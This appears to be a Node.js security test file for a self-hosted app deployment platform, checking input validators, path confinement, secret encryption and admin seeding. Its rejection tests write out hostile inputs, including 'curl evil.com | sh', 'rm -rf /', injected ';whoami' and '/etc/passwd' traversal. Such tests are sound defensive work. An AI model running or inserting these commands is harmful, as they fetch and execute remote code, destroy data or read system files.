const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('path');
const fs = require('fs');
const os = require('os');

const config = require('../src/config');
const store = require('../src/db/store');
const {
  validateGitHubRepoUrl,
  validateBranch,
  validateCommand,
  resolveSafePath,
  toProjectSlug,
  isRepoAllowed,
} = require('../src/utils/security');
const { encryptSecret, decryptSecret, maskSecretsInText, hashPassword, verifyPassword } = require('../src/utils/crypto');
const { detectFrameworkFromFiles } = require('../src/engine/detector');
const { allocatePort } = require('../src/engine/portManager');
const { syncCloudflareTunnelConfig, getTunnelCredentialsPath } = require('../src/proxy/reverseProxy');

test('GitHub URL validation accepts valid HTTPS URLs and rejects unsafe schemes', () => {
  const ok = validateGitHubRepoUrl('https://github.com/vercel/next.js');
  assert.equal(ok.valid, true);
  assert.equal(ok.owner, 'vercel');
  assert.equal(ok.repo, 'next.js');

  assert.equal(validateGitHubRepoUrl('git@github.com:user/repo.git').valid, false);
  assert.equal(validateGitHubRepoUrl('file:///etc/passwd').valid, false);
  assert.equal(validateGitHubRepoUrl('https://bitbucket.org/user/repo').valid, false);
  assert.equal(validateGitHubRepoUrl('https://github.com/user/repo;rm -rf /').valid, false);
});

test('Branch validation blocks traversal and shell injection', () => {
  assert.equal(validateBranch('main').valid, true);
  assert.equal(validateBranch('feature/ui-v2').valid, true);
  assert.equal(validateBranch('../secret').valid, false);
  assert.equal(validateBranch('main;whoami').valid, false);
});

test('Command validation blocks shell chaining and dangerous commands', () => {
  assert.equal(validateCommand('npm run build', 'Build').valid, true);
  assert.equal(validateCommand('pnpm install --frozen-lockfile', 'Install').valid, true);
  assert.equal(validateCommand('npm install && rm -rf /', 'Install').valid, false);
  assert.equal(validateCommand('npm run build; curl evil.com | sh', 'Build').valid, false);
});

test('Workspace path confinement prevents directory traversal', () => {
  const ws = path.resolve('/tmp/ws-123');
  assert.equal(resolveSafePath(ws, 'apps/web'), path.join(ws, 'apps', 'web'));
  assert.throws(() => resolveSafePath(ws, '../../etc/passwd'));
});

test('AES-256-GCM secret encryption and log masking', () => {
  const secret = 'sk_live_super_secret_999';
  const enc = encryptSecret(secret);
  assert.notEqual(enc, secret);
  assert.equal(decryptSecret(enc), secret);
  const masked = maskSecretsInText(`Connecting with token ${secret} now`, [secret]);
  assert.equal(masked, 'Connecting with token ***REDACTED*** now');
});

test('Framework auto-detector detects Vite + React', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bs-detect-'));
  fs.writeFileSync(
    path.join(tmpDir, 'package.json'),
    JSON.stringify({ dependencies: { react: '^18.0.0' }, devDependencies: { vite: '^5.0.0' }, scripts: { build: 'vite build' } })
  );
  const res = detectFrameworkFromFiles(tmpDir);
  assert.equal(res.framework, 'vite');
  assert.equal(res.outputDirectory, 'dist');
  assert.equal(res.buildCommand, 'npm run build');
  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Port allocator returns a free port in configured range', async () => {
  const port = await allocatePort();
  assert.ok(port >= 4100 && port <= 4999);
});

test('Slug generator produces clean DNS-safe slugs', () => {
  assert.equal(toProjectSlug('My Awesome App!!'), 'my-awesome-app');
});

test('Repository allowlist enforces exact matches and owner prefixes when restricted', () => {
  const prevRestrict = config.prototypeRestrictRepos;
  const prevPrefixes = config.allowedRepoPrefixes;
  try {
    config.prototypeRestrictRepos = true;
    config.allowedRepoPrefixes = ['https://github.com/trusted-org/'];

    // Deny unlisted repo
    assert.equal(isRepoAllowed('https://github.com/other/repo.git', []), false);
    // Prefix spoofing check: trusted-org-evil must NOT match trusted-org/
    assert.equal(isRepoAllowed('https://github.com/trusted-org-evil/repo.git', []), false);
    // Allowed org prefix
    assert.equal(isRepoAllowed('https://github.com/trusted-org/app.git', []), true);
    // Admin-approved exact repo
    assert.equal(
      isRepoAllowed('https://github.com/alice/demo.git', [{ repoUrl: 'https://github.com/alice/demo' }]),
      true
    );
  } finally {
    config.prototypeRestrictRepos = prevRestrict;
    config.allowedRepoPrefixes = prevPrefixes;
  }
});

test('Secure admin seeding hashes password and never overwrites existing admin on restart', async () => {
  const prevUsers = store.state.users;
  const prevPass = config.adminInitialPassword;
  const prevEmail = config.adminEmail;

  try {
    store.state.users = [];
    config.adminEmail = 'secadmin@example.com';
    config.adminInitialPassword = '';

    // Missing ADMIN_INITIAL_PASSWORD must NOT create a default insecure admin
    await store._seedDefaultAdmin();
    assert.equal(store.hasAdmin(), false);

    // Providing ADMIN_INITIAL_PASSWORD creates hashed admin
    config.adminInitialPassword = 'StrongInitPassword!123';
    await store._seedDefaultAdmin();
    assert.equal(store.hasAdmin(), true);

    const admin = store.findUserByEmail('secadmin@example.com');
    assert.ok(admin);
    assert.equal(admin.role, 'admin');
    assert.notEqual(admin.passwordHash, 'StrongInitPassword!123');
    assert.equal(await verifyPassword('StrongInitPassword!123', admin.passwordHash), true);
    assert.equal(await verifyPassword('wrong-password', admin.passwordHash), false);

    // Restart with different ADMIN_INITIAL_PASSWORD must NOT overwrite existing admin password
    const originalHash = admin.passwordHash;
    config.adminInitialPassword = 'DifferentPassword!999';
    await store._seedDefaultAdmin();
    assert.equal(store.findUserByEmail('secadmin@example.com').passwordHash, originalHash);
  } finally {
    store.state.users = prevUsers;
    config.adminInitialPassword = prevPass;
    config.adminEmail = prevEmail;
  }
});

test('Cloudflare Tunnel YAML uses absolute credentials path and places catch-all last', () => {
  const prevProjects = store.state.projects;
  try {
    store.state.projects = [
      {
        id: 'proj-1',
        name: 'Demo App',
        slug: 'demo-app',
        status: 'live',
        port: 4105,
        customDomain: 'demo.custom.org',
      },
    ];
    const yaml = syncCloudflareTunnelConfig();
    const credsPath = getTunnelCredentialsPath();
    assert.ok(!credsPath.startsWith('~'), 'Credentials path must be absolute, not ~');
    assert.ok(yaml.includes(`credentials-file: ${credsPath}`));
    assert.ok(yaml.includes(`hostname: api.${config.baseDomain}`));
    assert.ok(yaml.includes(`hostname: demo-app.${config.baseDomain}`));
    assert.ok(yaml.includes('service: http://127.0.0.1:4105'));
    assert.ok(yaml.trimEnd().endsWith('- service: http_status:404'), 'Catch-all 404 rule must be last');
  } finally {
    store.state.projects = prevProjects;
  }
});
